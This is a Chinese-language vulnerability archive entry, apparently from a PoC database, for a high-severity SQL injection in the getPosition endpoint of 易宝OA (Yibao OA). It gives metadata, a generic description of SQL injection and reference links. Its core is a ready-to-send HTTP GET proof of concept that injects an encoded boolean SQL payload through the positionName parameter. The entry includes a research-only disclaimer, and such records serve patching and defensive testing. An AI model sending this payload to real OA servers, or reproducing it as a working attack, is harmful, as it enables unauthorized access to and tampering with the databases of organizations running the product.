---
title: 易宝OA getPosition SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 易宝
product: 易宝OA
published: '2025-07-03 15:34:49'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/b493109d-c100-4192-925b-39ec7cedbc36
biupoc_url: https://poc.biu.life/ti/vWgmOOjgpNRzGmMlSCjpgt9J4Sg8Qkl5LhzGvEnSpaEbfLBQYrnA1bq0i3UyIpbbegEd608a-UloeVBXhuov
references:
- https://github.com/kk12-30/2025hvv
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://www.tutusec.com/author/3/page/17?tab=post&orderby=sales_volume&status=publish
- https://www.zhihu.com/question/652641802/answer/1927524838223901200
---

# 易宝OA getPosition SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vWgmOOjgpNRzGmMlSCjpgt9J4Sg8Qkl5LhzGvEnSpaEbfLBQYrnA1bq0i3UyIpbbegEd608a-UloeVBXhuov) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：易宝OA
- **收录日期**：2025-07-03 15:34:49
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
GET /SmartTradeScan/StockTake/getPosition?positionName=%27%20AND%202328%20IN%20(SELECT%20(CHAR(113)+CHAR(118)+CHAR(112)+CHAR(120)+CHAR(113)+(SELECT%20(CASE%20WHEN%20(2328=2328)%20THEN%20CHAR(49)%20ELSE%20CHAR(48)%20END))+CHAR(113)+CHAR(122)+CHAR(112)+CHAR(98)+CHAR(113)))%20AND%20%27EHJe%27=%27EHJe&stockRoomID=1&opeID=1&currentStatus=1&pickUpMode=11 HTTP/1.1
Host: 
Accept-Encoding: gzip, deflate, br
Accept: */*
Accept-Language: en-US;q=0.9,en;q=0.8
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Safari/537.36
Cache-Control: max-age=0
```

独立文件：[`pocs/2025/2025_易宝oa-getposition-sql注入漏洞.http`](../../pocs/2025/2025_易宝oa-getposition-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/b493109d-c100-4192-925b-39ec7cedbc36
- https://github.com/kk12-30/2025hvv
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://www.tutusec.com/author/3/page/17?tab=post&orderby=sales_volume&status=publish
- https://www.zhihu.com/question/652641802/answer/1927524838223901200
